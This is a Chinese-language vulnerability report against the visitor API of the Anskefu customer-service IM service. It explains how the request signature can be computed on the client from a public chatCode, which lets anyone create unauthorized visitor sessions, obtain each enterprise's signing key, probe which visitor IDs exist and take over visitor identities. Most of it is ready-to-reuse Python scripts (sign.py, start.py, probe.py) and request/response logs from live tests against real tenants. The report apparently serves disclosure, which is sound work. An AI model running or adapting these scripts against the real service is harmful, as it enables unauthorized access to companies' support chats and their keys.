# Anskefu 访客客服 IM SaaS — SIGN_TELNET 客户端可自算（用于构造未授权访客会话）

## 结论 / 影响

- 请求签名 SIGN_TELNET 的密钥 **就是 md5_hex(chatCode)**，chatCode（32 位 hex）明文出现在公开 H5：
  - `app.config.js` 里的 telnetCode / code 字段
  - 客服入口 `?code=<32hex>` 分享链接
- 只需 chatCode 即可 `POST /v1/visitor/start` 铸造该企业有效访客会话，响应下发：
  - `enterpriseInfo.key` = 企业级 IM 签名密钥（后续业务接口的 SIGN_KEY）
  - `visitorId`
  - `visitorToken`（HS256 JWT，`channels: ["visitor_broadcast:<企业id>"]`）
- 附带缺陷：
  1. 业务接口不校验会话身份，操作对象由请求体里的 visitorId 决定；存在 `code=0` / `code=11000"访客不存在"` 的存在性 oracle。
  2. 访客绑定身份由客户端自报的 `(username, identifier)` 决定且首见即持久——同一对值换全新 fingerprint 仍返回同一 visitorId，知晓某商户这对值即可接管其访客身份。

## 签名算法（H5 SDK 静态还原）

```
getMd5Val(e)                       = md5_hex(utf8(e))
k(SIGN_TELNET)                     = md5_hex(chatCode)
k(SIGN_KEY)                        = enterpriseInfo.key（由 /v1/visitor/start 下发）
待签参数 c = body ∪ {appid: chatCode, nonce_str: 6位随机, time_stamp: 秒级epoch}
s = 按 key 字典序 join('&', 'k=v')
    对象/数组 -> JSON.stringify（紧凑、无空格）
    null/undefined -> 生成空串后被剔除
    0 / '' / false -> 按 JS 字符串化保留
X-Signature = md5_hex(k + s + k)
```

请求头：`x-t-id: <chatCode>`、`X-Nonce`、`X-Signature`、`X-Timestamp`、`X-Sdk-Version: v2`

签名类型按路径分派：

| path 特征 | 类型 | 签名密钥 |
|---|---|---|
| 含 `/v1/visitor/start` | SIGN_TELNET | md5_hex(chatCode) |
| `/v1/server_time`、`/v1/common/img/upload`、`/v1/common/file/upload` | UN_SIGN | 不需要 |
| 其余 | SIGN_KEY | enterpriseInfo.key |

## 复现步骤

### 0) 可达性与时钟

```
GET https://api.anskefu.com/v1/server_time
-> HTTP 200 {"code":0,"data":<epoch>}
   响应头 server: APISIX/3.11.0
```

### 1) 控制组（必须做，排除伪造 200）

同一 `POST /v1/visitor/start`，body 完全相同，只改头部：

```
[1] 仅 x-t-id + X-Sdk-Version:v2
    -> {"code":10001,"msg":"签名参数为空"}
[2] x-t-id + X-Nonce + X-Signature=000...0 + X-Timestamp + X-Sdk-Version:v2
    -> {"code":10001,"msg":"签名验证失败"}
```

两条文案不同 ⇒ 服务端确实解析并校验了签名，不是统一伪造响应。

### 2) 自算 SIGN_TELNET 铸造会话

```
POST https://api.anskefu.com/v1/visitor/start
x-t-id: <chatCode 32hex>
X-Nonce: <6位随机>
X-Signature: md5_hex(k + s + k)      # k = md5_hex(chatCode)
X-Timestamp: <epoch>
X-Sdk-Version: v2
Content-Type: application/json

{"fingerprint":"<32hex>","visitorId":"","source":"web","title":"",
 "url":"https://<任意同企业H5>/","refererUrl":"https://<任意同企业H5>/",
 "username":"","identifier":"","version":"v2"}
```

成功回显（敏感值已脱敏）：

```json
{"code":0,"msg":"","data":{
  "config":{"consultTypes":[{"label":"订单咨询","value":1},{"label":"仲裁咨询","value":2},{"label":"司法咨询","value":3}]},
  "enterpriseInfo":{"code":"<chatCode>","id":"<企业id>","name":"<企业名>","key":"<REDACTED 企业级SIGN_KEY>"},
  "imInfo":{"wsAddr":"ws://ws.anskefu.com","wssAddr":"wss://ws.anskefu.com"},
  "visitorId":"V<25位>",
  "visitorToken":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.<REDACTED>"
}}
```

`visitorToken` 载荷：`{"sub":"<visitorId>","exp":...,"iat":...,"channels":["visitor_broadcast:<企业id>"]}`

换不同企业的 chatCode 重复上述步骤，均应各自 `code=0` 并下发各自 key（实测 3 个企业全部成立）。

### 3) 用下发的 key 签调业务接口（SIGN_KEY）

```
POST /v1/visitor/conversation_history
x-t-id: <chatCode> / X-Nonce / X-Signature(用 enterpriseInfo.key 重算) / X-Timestamp / X-Sdk-Version: v2
{"page":1,"visitorId":"<自己的 visitorId>"}
-> {"code":0,"msg":"","data":{"data":[],"total":0}}
```

判据与 oracle：

- 自建 visitorId → `code=0`
- 不存在 / 外租户 visitorId → `{"code":11000,"msg":"访客不存在"}`

同类可签调接口（body 中 ID 决定对象，服务端不绑定会话身份）：

- `/v1/visitor/un_evaluated_conversation_list`（`visitorUid`）
- `/v1/visitor/send_message`
- `/v1/visitor/agent/scheduler`（参数不全回 `code=10000 非法请求参数`，注意与无权限区分）

### 4) 访客身份接管验证

```
start{fingerprint:"fpT1…", username:"acct_test1", identifier:"mch_1001"} -> visitorId=V<A>
start{fingerprint:"fpT2…", username:"acct_test1", identifier:"mch_1001"} -> visitorId=V<A>   # 同一 ID
```

结论：绑定身份由客户端自报的 `(username, identifier)` 决定且首见即持久；服务端不认证该对值。

## 失败常见原因

1. 签名串漏了 `appid` / `nonce_str` / `time_stamp`，或没有把 body 原字段一起参与排序。
2. 对象/数组没有按 JSON.stringify 紧凑格式序列化（多空格、单引号都会失败）。
3. 错误地把 `0` / `''` / `false` 当空串剔除——JS 端只剔除 null/undefined 生成的空段。
4. 用 SIGN_TELNET 打业务接口（应为 SIGN_KEY），或业务接口忘了换成下发的 key。
5. 本机挂代理，拿到的是代理页 HTML，误判为 200/code=0。Python 用 `ProxyHandler({})`，curl 用 `--noproxy '*'`。
6. chatCode 不是该企业真正的 telnetCode：租户解析就失败，报错与签名错误不同，别混为“算法错”。

## 脚本（可直接复用）

### sign.py — 算法

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Anskefu 访客 SDK 签名复现：SIGN_TELNET / SIGN_KEY / UN_SIGN"""
import hashlib, json, random, time

def md5_hex(s):
    if not isinstance(s, str):
        s = str(s)
    return hashlib.md5(s.encode('utf-8')).hexdigest()

def js_truthy(v):
    if v is None or v is False:
        return False
    if isinstance(v, (int, float)) and not isinstance(v, bool):
        return v != 0
    if isinstance(v, str):
        return v != ''
    return True   # dict/list/True

def js_str(v):
    if isinstance(v, (dict, list)):
        return json.dumps(v, separators=(',', ':'), ensure_ascii=False)
    if isinstance(v, bool):
        return 'true' if v else 'false'
    return str(v)

def sign_params(params, sign_key):
    parts = []
    for k in sorted(params.keys()):
        v = params[k]
        if js_truthy(v):
            parts.append(f"{k}={js_str(v)}")
        elif v is None:
            parts.append("")
        else:
            parts.append(f"{k}={js_str(v)}")   # 0 / '' / false
    s = '&'.join(p for p in parts if p)
    return md5_hex(sign_key + s + sign_key), s

SIGN_TELNET, SIGN_KEY, UN_SIGN = 1, 2, 0

def sign_type_for(path):
    if '/v1/visitor/start' in path:
        return SIGN_TELNET
    if any(u in path for u in ['/v1/server_time', '/v1/common/img/upload', '/v1/common/file/upload']):
        return UN_SIGN
    return SIGN_KEY

def make_headers(path, body, telnet_code, telnet_key=None, ts=None):
    st = sign_type_for(path)
    headers = {'x-t-id': telnet_code, 'X-Sdk-Version': 'v2'}
    if st == UN_SIGN:
        return headers, {}
    key = md5_hex(telnet_code) if st == SIGN_TELNET else (telnet_key or '')
    if not key:
        raise ValueError('no sign key')
    c = dict(body or {})
    nonce = random.randint(100000, 999999)
    if ts is None:
        ts = int(time.time())
    c['appid'] = telnet_code
    c['nonce_str'] = nonce
    c['time_stamp'] = ts
    sig, s = sign_params(c, key)
    headers.update({'X-Nonce': str(nonce), 'X-Signature': sig, 'X-Timestamp': str(ts)})
    return headers, {'sign_type': st, 'sign_key': key[:8] + '...',
                     'signed_string': s, 'signature': sig, 'nonce': nonce, 'timestamp': ts}
```

### start.py — 铸造访客会话

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import json, sys, os, urllib.request, urllib.error
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from sign import make_headers

BASE = 'https://api.anskefu.com'
UA = 'Mozilla/5.0'

def start(code, fp):
    body = {"fingerprint": fp, "visitorId": "", "source": "web", "title": "",
            "url": "https://h5.example.com/home/index",
            "refererUrl": "https://h5.example.com/home/index",
            "username": "", "identifier": "", "version": "v2"}
    h, dbg = make_headers('/v1/visitor/start', body, code)
    h['User-Agent'] = UA; h['Content-Type'] = 'application/json'
    req = urllib.request.Request(BASE + '/v1/visitor/start',
                                 data=json.dumps(body).encode(), headers=h, method='POST')
    op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        r = op.open(req, timeout=25); st, txt = r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        st, txt = e.code, e.read().decode('utf-8', 'replace')
    return st, txt

if __name__ == '__main__':
    code = sys.argv[1]; fp = sys.argv[2] if len(sys.argv) > 2 else 'fp' + code[:12]
    st, txt = start(code, fp)
    print('HTTP', st); print(txt)
```

### probe.py — SIGN_KEY 业务接口

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import json, sys, os, urllib.request, urllib.error
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from sign import make_headers

BASE = 'https://api.anskefu.com'
CODE = sys.argv[0] and None   # 运行时填 chatCode
KEY  = None                   # enterpriseInfo.key

def call(method, path, code, key, body=None, params=None, timeout=25):
    signed_obj = body if method == 'POST' else (params or {})
    h, dbg = make_headers(path, signed_obj, code, key)
    h['User-Agent'] = 'Mozilla/5.0'
    h['Accept'] = 'application/json, text/plain, */*'
    url = BASE + path
    if params:
        from urllib.parse import urlencode
        url += '?' + urlencode(params)
    data = None
    if method == 'POST':
        h['Content-Type'] = 'application/json'
        data = json.dumps(body if body is not None else {}).encode()
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        r = op.open(req, timeout=timeout); st, txt = r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        st, txt = e.code, e.read().decode('utf-8', 'replace')
    return st, txt, dbg

# 用法:
#   st, txt, dbg = call('POST', '/v1/visitor/conversation_history', '<chatCode>', '<enterprise key>',
#                       body={"page": 1, "visitorId": "<visitorId>"})
#   st, txt, dbg = call('POST', '/v1/visitor/un_evaluated_conversation_list', '<chatCode>', '<enterprise key>',
#                       body={"page": 1, "limit": 10, "visitorUid": "<visitorId>"})
```

## 实测记录（脱敏）

| # | 请求 | 结果 |
|---|---|---|
| 1 | GET /v1/server_time（无头） | 200 `{"code":0,"data":<epoch>}`，server: APISIX/3.11.0 |
| 2 | POST /v1/visitor/start，仅 x-t-id | `{"code":10001,"msg":"签名参数为空"}` |
| 3 | 同上 + 随机 32×0 签名 | `{"code":10001,"msg":"签名验证失败"}` |
| 4 | 同上 + 自算 SIGN_TELNET | `code=0`，下发 enterpriseInfo.key / visitorId / visitorToken；3 个不同企业均成立 |
| 5 | 用 key 签 conversation_history，自建 visitorId | `{"code":0,"data":{"data":[],"total":0}}` |
| 6 | 同上换不存在 / 外租户 visitorId | `{"code":11000,"msg":"访客不存在"}` |
| 7 | 同 (username, identifier) 换 fingerprint 两次 start | 返回同一 visitorId |

## 影响边界

- 拿到某企业 chatCode ⇒ 获得该企业级 IM 签名密钥（可签调全部访客侧 API），无需任何登录态。
- 会话/消息对象仍按企业隔离，跨企业 visitorId 返回 11000；但同一企业内，对象 ID 由请求体决定，且 (username, identifier) 可自选并持久复用，存在接管具体访客身份的路径。
- 本条为 medium：直接价值在“未授权进入企业客服 IM 面 + 取得企业级签名密钥”，不等同于资金面接管。